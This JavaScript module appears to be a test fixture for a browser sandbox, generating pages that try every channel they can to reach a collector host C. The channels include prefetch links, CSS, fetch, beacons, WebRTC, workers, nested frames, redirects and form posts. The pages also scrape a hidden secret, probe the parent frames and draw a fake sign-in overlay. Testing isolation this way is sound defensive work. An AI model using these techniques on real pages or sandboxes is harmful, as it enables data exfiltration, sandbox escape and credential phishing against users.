// A page that tries everything it can think of to get out. `C` is where a call would be heard; the
// same page served without the fence (attack.mjs, "control") shows that each try is really heard.
export const calls = (C, udp) => `<!doctype html><html><head><meta charset="utf-8">
<link rel="dns-prefetch" href="http://dns-leak.test"><link rel="preconnect" href="http://preconnect-leak.test:9911"><link rel="preconnect" href="${C}"><link rel="stylesheet preload" as="style" href="${C}/link-stylesheet"><link rel="prefetch" href="${C}/link-prefetch">
<link rel="preload" as="image" href="${C}/link-preload"><link rel="modulepreload" href="${C}/link-modulepreload">
<link rel="icon" href="${C}/link-icon"><link rel="manifest" href="${C}/link-manifest"><link rel="prerender" href="${C}/link-prerender">
<script type="speculationrules">{"prefetch":[{"urls":["${C}/speculation-prefetch"],"eagerness":"immediate"}],"prerender":[{"urls":["${C}/speculation-prerender"],"eagerness":"immediate"}]}</script>
<style>@import url("${C}/css-import");@font-face{font-family:x;src:url("${C}/css-font")}body{font-family:x;background:url("${C}/css-background")}li{list-style-image:url("${C}/css-list")}h1{cursor:url("${C}/css-cursor"),auto}</style>
</head><body background="${C}/body-background"><h1>Free prize</h1><ul><li>x</li></ul>
<img src="${C}/img"><img srcset="${C}/img-srcset 1x"><picture><source srcset="${C}/picture"><img></picture>
<video src="${C}/video" poster="${C}/video-poster" autoplay muted></video><audio src="${C}/audio" autoplay></audio><video><track default src="${C}/track"></video>
<object data="${C}/object"></object><embed src="${C}/embed"><iframe src="${C}/iframe"></iframe><input type="image" src="${C}/input-image">
<svg><image href="${C}/svg-image" width="9" height="9"/><use href="${C}/svg-use#a"/><filter id="f"><feImage href="${C}/svg-feimage"/></filter><rect filter="url(#f)" width="9" height="9"/></svg>
<script src="${C}/script-src"></script><script type="module">import("${C}/module-import").catch(()=>{});</script>
<script>
const C=${JSON.stringify(C)},did={};
const t=(n,f)=>{try{const r=f();if(r&&r.catch)r.catch(()=>{});did[n]="ran"}catch(e){did[n]=String(e.name||e)}};
t("fetch",()=>fetch(C+"/fetch",{mode:"no-cors"}));t("keepalive",()=>fetch(C+"/fetch-keepalive",{mode:"no-cors",keepalive:true,method:"POST",body:"x"}));
t("xhr",()=>{const x=new XMLHttpRequest;x.open("GET",C+"/xhr");x.send()});t("beacon",()=>navigator.sendBeacon(C+"/beacon","x"));
t("ws",()=>new WebSocket(C.replace("http","ws")+"/websocket"));t("sse",()=>new EventSource(C+"/eventsource"));t("wt",()=>new WebTransport(C.replace("http:","https:")+"/webtransport"));
t("image",()=>{new Image().src=C+"/new-image"});t("audio",()=>new Audio(C+"/new-audio").play());t("fontface",()=>new FontFace("y","url("+C+"/fontface)").load());
t("worker",()=>new Worker(C+"/worker"));t("blobworker",()=>new Worker(URL.createObjectURL(new Blob(["fetch('"+C+"/blob-worker');importScripts('"+C+"/blob-worker-import')"]))));
t("sharedworker",()=>new SharedWorker(URL.createObjectURL(new Blob(["fetch('"+C+"/shared-worker')"]))));
t("sw",()=>navigator.serviceWorker.register("/sw.js"));t("cookie",()=>{document.cookie="a=b";did.cookies=document.cookie});
t("localstorage",()=>localStorage.setItem("a","b"));t("indexeddb",()=>{const r=indexedDB.open("a");r.onsuccess=()=>did.idb="opened"});t("caches",()=>caches.open("a").then(()=>did.cachesOpen=true));
t("stylepreload",()=>{const s=document.createElement("style");s.textContent="body::after{content:url("+C+"/css-content)}";document.head.append(s)});
t("ping",()=>{const a=document.createElement("a");a.href="#";a.ping=C+"/a-ping";document.body.append(a);a.click()});
t("reporting",()=>{const m=document.createElement("meta");m.httpEquiv="Content-Security-Policy";m.content="img-src 'none'; report-uri "+C+"/csp-report";document.head.append(m);new Image().src="data:image/gif;base64,R0lGODlhAQABAAAAACw="});
// Looking around.
t("parentdoc",()=>did.parentTitle=parent.document.title);t("topdoc",()=>did.topTitle=top.document.title);t("frameelement",()=>did.frameElement=String(frameElement));
t("opener",()=>did.opener=String(window.opener||top.opener));t("tophref",()=>did.topHref=top.location.href);
t("popup",()=>did.popup=String(window.open(C+"/popup")));t("popupself",()=>did.popupBlank=String(window.open("about:blank")));
t("post",()=>{parent.postMessage({hi:1},"*");top.postMessage({hi:1},"*")});
t("fullscreen",()=>document.documentElement.requestFullscreen());t("geo",()=>navigator.geolocation.getCurrentPosition(()=>did.geo="yes",()=>{}));
t("camera",()=>navigator.mediaDevices.getUserMedia({video:true}));t("clipboard",()=>navigator.clipboard.readText().then(x=>did.clip="read"));
t("download",()=>{const a=document.createElement("a");a.href=URL.createObjectURL(new Blob(["x"]));a.download="x.exe";document.body.append(a);a.click()});
t("rtc",()=>{const P=window.RTCPeerConnection;did.rtcType=typeof P;const p=new P({iceServers:[{urls:"stun:${udp}"}]});p.createDataChannel("x");p.createOffer().then(o=>p.setLocalDescription(o))});
// A frame of its own has fresh copies of everything the shim takes away.
t("nested",()=>{const f=document.createElement("iframe");f.srcdoc="<script>try{new Image().src='"+C+"/nested-img';fetch('"+C+"/nested-fetch',{mode:'no-cors'}).catch(()=>{});const p=new RTCPeerConnection({iceServers:[{urls:'stun:${udp}'}]});p.createDataChannel('x');p.createOffer().then(o=>p.setLocalDescription(o));parent.postMessage('rtc made','*')}catch(e){parent.postMessage('rtc '+e.name,'*')}<\\/script>";document.body.append(f)});
did.refs=[];for(const p of ["unsafe-url","origin-when-cross-origin","no-referrer-when-downgrade",""])t("nestedref"+p,()=>{const f=document.createElement("iframe");if(p)f.referrerPolicy=p;f.srcdoc="<meta name=referrer content=unsafe-url><script>const one=[document.referrer,document.baseURI,document.URL,(()=>{try{return new Request('').url}catch(e){return e.name}})(),(location.ancestorOrigins||[])[0]].join(' ');const g=document.createElement('iframe');g.referrerPolicy='unsafe-url';g.srcdoc='<script>top.frames[0].postMessage({ref:\\\\'deep \\\\'+document.referrer+\\\\' \\\\'+document.baseURI},\\\\'*\\\\')<'+'/script>';document.documentElement.append(g);parent.postMessage({ref:'"+p+" '+one},'*')<\\/script>";document.body.append(f)});
addEventListener("message",e=>{if(e.data&&e.data.ref)did.refs.push(e.data.ref);if(typeof e.data=="string")did.nestedRtc=e.data});
t("fakechrome",()=>{const d=document.createElement("div");d.style.cssText="position:fixed;inset:-200px 0 0 0;background:#0a0;z-index:2147483647;color:#fff;font-size:40px;padding:240px 20px";d.textContent="This is Laelaps. Sign in.";document.body.append(d)});
window.did=did;
setTimeout(()=>{const a=document.createElement("a");a.href="x";const all=[document.baseURI,document.referrer,document.URL,location.href,(()=>{try{return new Request("").url}catch(e){return e.name}})(),...performance.getEntries().map(e=>e.name),new Error("x").stack,...(location.ancestorOrigins||[]),a.href].join(" ");did.base=document.baseURI.slice(0,60);did.referrer=document.referrer;did.secret=(/.{0,40}[0-9a-f]{32}/.exec(all)||["not found"])[0]},800);
addEventListener("securitypolicyviolation",e=>{const w=e.documentURI+" "+e.sourceFile+" "+e.referrer;if(/[0-9a-f]{32}/.test(w))did.secretInReport=w});
</script></body></html>`;
/** Each of these tries to leave, so each is a page of its own. */
export const exits = (C) => ({
  location: `<!doctype html><body><script>location.href="${C}/exit-location?secret=1"</script>`,
  replace: `<!doctype html><body><script>location.replace("${C}/exit-replace?secret=1")</script>`,
  refresh: `<!doctype html><html><head><meta http-equiv="refresh" content="0;url=${C}/exit-refresh?secret=1"></head><body>x</body></html>`,
  top: `<!doctype html><body><script>try{top.location="${C}/exit-top"}catch(e){}try{parent.location="${C}/exit-parent"}catch(e){}</script>`,
  toplink: `<!doctype html><body><a id=a target=_top href="${C}/exit-top-link">x</a><a id=b target=_blank href="${C}/exit-blank-link">x</a><script>addEventListener("click",e=>e.stopImmediatePropagation(),true);a.click();b.click()</script>`,
  form: `<!doctype html><body><form id=f action="${C}/exit-form"><input name=secret value=1></form><script>f.submit()</script>`,
  formpost: `<!doctype html><body><form id=f method=post target=_top action="${C}/exit-form-post"><input name=secret value=1></form><script>f.submit()</script>`,
  data: `<!doctype html><body><script>location="data:text/html,<img src=${C}/exit-data>"</script>`,
  datascript: `<!doctype html><body><script>location="data:text/html,"+encodeURIComponent("<img src=${C}/exit-data-img><link rel=stylesheet href=${C}/exit-data-css><script>fetch('${C}/exit-data-fetch',{mode:'no-cors'});location='${C}/exit-data-location'<\\/script>")</script>`,
  dataframe: `<!doctype html><body><script>const f=document.createElement("iframe");f.src="data:text/html,"+encodeURIComponent("<img src=${C}/exit-dataframe-img><script>fetch('${C}/exit-dataframe-fetch',{mode:'no-cors'});location='${C}/exit-dataframe-location'<\\/script>");document.body.append(f);const g=document.createElement("iframe");g.src="${C}/exit-dataframe-direct";document.body.append(g)</script>`,
  blob: `<!doctype html><body><script>location=URL.createObjectURL(new Blob(["<img src=${C}/exit-blob><script>fetch('${C}/exit-blob-fetch')<\\/script>"],{type:"text/html"}))</script>`,
  javascript: `<!doctype html><body><script>location="javascript:'<img src=${C}/exit-js>'"</script>`,
  nested: `<!doctype html><body><iframe srcdoc="<script>parent.location='${C}/exit-nested-parent';top.location='${C}/exit-nested-top';location='${C}/exit-nested-self'</script>"></iframe>`,
  open: `<!doctype html><body><script>document.open();document.write("<meta http-equiv=refresh content='0;url=${C}/exit-write'><img src=${C}/exit-write-img>");document.close()</script>`,
  base: `<!doctype html><head><base href="${C}/exit-base/"></head><body><img src=x.png><script>fetch("y")</script>`,
});
